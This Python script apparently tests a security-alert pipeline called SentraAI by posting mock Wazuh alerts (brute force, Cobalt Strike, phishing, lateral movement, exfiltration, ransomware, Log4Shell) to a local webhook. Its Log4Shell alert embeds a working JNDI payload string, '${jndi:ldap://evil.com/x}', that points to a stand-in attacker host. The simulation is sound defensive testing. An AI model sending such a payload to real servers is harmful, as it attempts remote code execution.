#!/usr/bin/env python3
"""
SentraAI - Attack Simulation Test Script
Sends realistic Wazuh alerts to the SentraAI webhook for testing and demo purposes.
"""

import json
import time
import requests
import sys
from datetime import datetime
from typing import Dict, Any

# Configuration
WEBHOOK_URL = "http://localhost:5678/webhook-test/wazuh/alert"  # Test webhook
# WEBHOOK_URL = "https://sentryai.yourdomain.com/webhook/wazuh/alert"  # Production webhook

# Attack presets - matching the dashboard presets
ATTACKS = {
    "ssh-brute": {
        "name": "SSH Brute Force (T1110)",
        "risk": "High",
        "payload": {
            "id": f"ssh-{int(time.time())}",
            "timestamp": datetime.utcnow().isoformat() + "Z",
            "rule": {
                "id": "5710",
                "level": 10,
                "description": "SSHD authentication failed",
                "groups": ["authentication_failed"],
                "mitre": {"id": "T1110", "technique": "Brute Force", "tactic": "Credential Access"}
            },
            "agent": {"id": "001", "name": "web-server-01", "ip": "10.0.1.50"},
            "data": {"srcip": "203.0.113.45", "user": "admin", "dstport": 22},
            "full_log": "Oct 26 10:00:00 web-server-01 sshd[1234]: Failed password for admin from 203.0.113.45 port 22 ssh2",
            "location": "/var/log/auth.log"
        }
    },
    "malware-hash": {
        "name": "Cobalt Strike Beacon (T1059)",
        "risk": "Critical",
        "payload": {
            "id": f"mal-{int(time.time())}",
            "timestamp": datetime.utcnow().isoformat() + "Z",
            "rule": {
                "id": "100002",
                "level": 12,
                "description": "Suspicious file detected - Cobalt Strike beacon",
                "groups": ["malware", "trojan"],
                "mitre": {"id": "T1059", "technique": "Command and Scripting Interpreter", "tactic": "Execution"}
            },
            "agent": {"id": "002", "name": "workstation-05", "ip": "10.0.2.10"},
            "data": {
                "srcip": "198.51.100.23",
                "user": "jdoe",
                "file_hash": "e3b0c44298fc1c149afbf4c8996fb92427ae41e4649b934ca495991b7852b855",
                "file_path": "C:\\Users\\jdoe\\AppData\\Local\\Temp\\update.exe"
            },
            "full_log": "Windows Defender detected Trojan:Win32/CobaltStrike in C:\\Users\\jdoe\\AppData\\Local\\Temp\\update.exe",
            "location": "/var/log/syslog"
        }
    },
    "phishing": {
        "name": "Credential Phishing (T1566)",
        "risk": "High",
        "payload": {
            "id": f"phish-{int(time.time())}",
            "timestamp": datetime.utcnow().isoformat() + "Z",
            "rule": {
                "id": "100003",
                "level": 9,
                "description": "Phishing link clicked - credential harvesting",
                "groups": ["phishing", "credential_theft"],
                "mitre": {"id": "T1566", "technique": "Phishing: Spearphishing Link", "tactic": "Initial Access"}
            },
            "agent": {"id": "003", "name": "laptop-12", "ip": "10.0.3.45"},
            "data": {"srcip": "203.0.113.89", "user": "asmith", "url": "http://payroll-services-xyz.com/login", "domain": "payroll-services-xyz.com"},
            "full_log": "User asmith clicked http://payroll-services-xyz.com/login from Outlook - credential harvesting page",
            "location": "/var/log/proxy.log"
        }
    },
    "lateral-movement": {
        "name": "PsExec Lateral Movement (T1021)",
        "risk": "Critical",
        "payload": {
            "id": f"lat-{int(time.time())}",
            "timestamp": datetime.utcnow().isoformat() + "Z",
            "rule": {
                "id": "100004",
                "level": 12,
                "description": "SMB lateral movement - PsExec execution",
                "groups": ["lateral_movement", "privilege_escalation"],
                "mitre": {"id": "T1021.002", "technique": "Remote Services: SMB/Windows Admin Shares", "tactic": "Lateral Movement"}
            },
            "agent": {"id": "004", "name": "file-server-02", "ip": "10.0.4.20"},
            "data": {"srcip": "10.0.1.50", "user": "svc_backup", "dstip": "10.0.4.20", "service": "PsExec", "process": "cmd.exe"},
            "full_log": "PsExec execution from web-server-01 (10.0.1.50) to file-server-02 (10.0.4.20) as svc_backup - suspicious service creation",
            "location": "/var/log/security.log"
        }
    },
    "data-exfil": {
        "name": "Data Exfiltration (T1041)",
        "risk": "Critical",
        "payload": {
            "id": f"exfil-{int(time.time())}",
            "timestamp": datetime.utcnow().isoformat() + "Z",
            "rule": {
                "id": "100005",
                "level": 13,
                "description": "Large data upload to rare destination - possible exfiltration",
                "groups": ["data_exfiltration", "anomaly"],
                "mitre": {"id": "T1041", "technique": "Exfiltration Over Command and Control Channel", "tactic": "Exfiltration"}
            },
            "agent": {"id": "005", "name": "db-server-01", "ip": "10.0.5.10"},
            "data": {"srcip": "10.0.5.10", "user": "db_admin", "dstip": "45.77.123.89", "bytes": 2147483648, "protocol": "HTTPS", "destination_asn": "AS394921"},
            "full_log": "DB server uploaded 2.1GB to 45.77.123.89 (AS394921 - bulletproof hosting) over HTTPS in 5 minutes - abnormal for this host",
            "location": "/var/log/firewall.log"
        }
    },
    "ransomware": {
        "name": "LockBit Ransomware (T1486)",
        "risk": "Critical",
        "payload": {
            "id": f"ransom-{int(time.time())}",
            "timestamp": datetime.utcnow().isoformat() + "Z",
            "rule": {
                "id": "100006",
                "level": 15,
                "description": "Ransomware encryption detected - LockBit 3.0",
                "groups": ["ransomware", "impact", "encryption"],
                "mitre": {"id": "T1486", "technique": "Data Encrypted for Impact", "tactic": "Impact"}
            },
            "agent": {"id": "006", "name": "fileserver-01", "ip": "10.0.6.50"},
            "data": {"srcip": "10.0.6.50", "user": "svc_backup", "file_extension": ".lockbit", "ransom_note": "LOCKBIT_README.txt"},
            "full_log": "LockBit 3.0 ransomware encrypting files on fileserver-01 - .lockbit extension added, ransom note dropped in all directories",
            "location": "/var/log/edr.log"
        }
    },
    "web-exploit": {
        "name": "Log4Shell Exploit (T1190)",
        "risk": "Critical",
        "payload": {
            "id": f"webexp-{int(time.time())}",
            "timestamp": datetime.utcnow().isoformat() + "Z",
            "rule": {
                "id": "100007",
                "level": 14,
                "description": "Log4Shell exploitation attempt",
                "groups": ["exploit", "web", "rce"],
                "mitre": {"id": "T1190", "technique": "Exploit Public-Facing Application", "tactic": "Initial Access"}
            },
            "agent": {"id": "001", "name": "web-server-01", "ip": "10.0.1.50"},
            "data": {"srcip": "203.0.113.45", "user": "", "url": "http://web-server-01/api?x=${jndi:ldap://evil.com/x}"},
            "full_log": "WAF blocked Log4Shell payload in HTTP header: ${jndi:ldap://evil.com/x} from 203.0.113.45",
            "location": "/var/log/nginx/access.log"
        }
    },
    "no-iocs": {
        "name": "False Positive / Policy Violation",
        "risk": "Low",
        "payload": {
            "id": f"noioc-{int(time.time())}",
            "timestamp": datetime.utcnow().isoformat() + "Z",
            "rule": {
                "id": "5711",
                "level": 3,
                "description": "Service account authentication failure",
                "groups": ["authentication_failed"],
                "mitre": {"id": "T1110.003", "technique": "Password Spraying", "tactic": "Credential Access"}
            },
            "agent": {"id": "007", "name": "monitoring-host", "ip": "10.0.5.50"},
            "data": {"srcip": "10.0.5.50", "user": "svc_monitor"},
            "full_log": "Oct 26 10:00:00 monitoring-host sshd[1234]: Failed password for svc_monitor from 10.0.5.50 port 22 ssh2",
            "location": "/var/log/auth.log"
        }
    }
}

def send_attack(attack_key: str, webhook_url: str = WEBHOOK_URL) -> Dict[str, Any]:
    """Send a single attack to the webhook."""
    if attack_key not in ATTACKS:
        return {"error": f"Unknown attack: {attack_key}"}

    attack = ATTACKS[attack_key]
    payload = attack["payload"]

    print(f"\n🚀 Sending: {attack['name']} [{attack['risk']}]")
    print(f"   Alert ID: {payload['id']}")
    print(f"   Source IP: {payload['data'].get('srcip', 'N/A')}")
    print(f"   Rule: {payload['rule']['description']}")
    print(f"   MITRE: {payload['rule']['mitre']['id']} - {payload['rule']['mitre']['technique']}")

    try:
        response = requests.post(
            webhook_url,
            json=payload,
            headers={"Content-Type": "application/json"},
            timeout=60
        )

        if response.status_code == 200:
            result = response.json()
            print(f"✅ Success! Report ID: {result.get('report_id', 'N/A')}")
            print(f"   Risk Level: {result.get('risk_level', 'N/A')}")
            return {"success": True, "result": result}
        else:
            print(f"❌ Failed: HTTP {response.status_code}")
            print(f"   Response: {response.text}")
            return {"success": False, "status": response.status_code, "response": response.text}

    except requests.exceptions.Timeout:
        print("❌ Timeout - workflow took too long")
        return {"success": False, "error": "timeout"}
    except requests.exceptions.ConnectionError:
        print("❌ Connection error - is n8n running?")
        return {"success": False, "error": "connection"}
    except Exception as e:
        print(f"❌ Error: {e}")
        return {"success": False, "error": str(e)}

def run_all_attacks(webhook_url: str = WEBHOOK_URL, delay: int = 3):
    """Run all attacks in sequence."""
    print("=" * 60)
    print("SentraAI - Full Attack Simulation Suite")
    print("=" * 60)
    print(f"Webhook: {webhook_url}")
    print(f"Attacks: {len(ATTACKS)}")
    print(f"Delay: {delay}s between attacks")
    print("=" * 60)

    results = {}
    for key, attack in ATTACKS.items():
        results[key] = send_attack(key, webhook_url)
        if key != list(ATTACKS.keys())[-1]:
            print(f"   Waiting {delay}s...")
            time.sleep(delay)

    # Summary
    print("\n" + "=" * 60)
    print("SUMMARY")
    print("=" * 60)
    success_count = sum(1 for r in results.values() if r.get("success"))
    print(f"Total: {len(results)} | Successful: {success_count} | Failed: {len(results) - success_count}")

    for key, result in results.items():
        attack = ATTACKS[key]
        status = "✅" if result.get("success") else "❌"
        print(f"  {status} {attack['name']} [{attack['risk']}]")

    return results

def run_specific_attacks(attack_keys: list, webhook_url: str = WEBHOOK_URL, delay: int = 3):
    """Run specific attacks."""
    print("=" * 60)
    print(f"SentraAI - Running {len(attack_keys)} attacks")
    print("=" * 60)

    results = {}
    for key in attack_keys:
        if key in ATTACKS:
            results[key] = send_attack(key, webhook_url)
            if key != attack_keys[-1]:
                time.sleep(delay)
        else:
            print(f"❌ Unknown attack: {key}")
            results[key] = {"error": "unknown attack"}

    return results

def interactive_mode(webhook_url: str = WEBHOOK_URL):
    """Interactive attack selection."""
    while True:
        print("\n" + "=" * 50)
        print("SentraAI Attack Simulator - Interactive Mode")
        print("=" * 50)
        for i, (key, attack) in enumerate(ATTACKS.items(), 1):
            print(f"  {i}. {attack['name']} [{attack['risk']}]")
        print("  a. Run ALL attacks")
        print("  q. Quit")

        choice = input("\nSelect attack (1-8, a, q): ").strip().lower()

        if choice == 'q':
            break
        elif choice == 'a':
            run_all_attacks(webhook_url)
        elif choice.isdigit():
            idx = int(choice) - 1
            if 0 <= idx < len(ATTACKS):
                key = list(ATTACKS.keys())[idx]
                send_attack(key, webhook_url)
            else:
                print("Invalid selection")
        else:
            print("Invalid selection")

def main():
    import argparse
    parser = argparse.ArgumentParser(description="SentraAI Attack Simulator")
    parser.add_argument("--url", default=WEBHOOK_URL, help="Webhook URL")
    parser.add_argument("--delay", type=int, default=3, help="Delay between attacks (seconds)")
    parser.add_argument("--all", action="store_true", help="Run all attacks")
    parser.add_argument("--attacks", nargs="+", help="Run specific attacks (e.g., ssh-brute phishing)")
    parser.add_argument("--interactive", "-i", action="store_true", help="Interactive mode")
    parser.add_argument("--list", action="store_true", help="List available attacks")

    args = parser.parse_args()

    if args.list:
        print("Available attacks:")
        for key, attack in ATTACKS.items():
            print(f"  {key:20} - {attack['name']} [{attack['risk']}]")
        return

    if args.interactive:
        interactive_mode(args.url)
    elif args.all:
        run_all_attacks(args.url, args.delay)
    elif args.attacks:
        run_specific_attacks(args.attacks, args.url, args.delay)
    else:
        # Default: run critical attacks for demo
        demo_attacks = ["ssh-brute", "malware-hash", "phishing", "lateral-movement", "data-exfil"]
        print("Running demo attacks (use --all for all, --list to see options)")
        run_specific_attacks(demo_attacks, args.url, args.delay)

if __name__ == "__main__":
    main()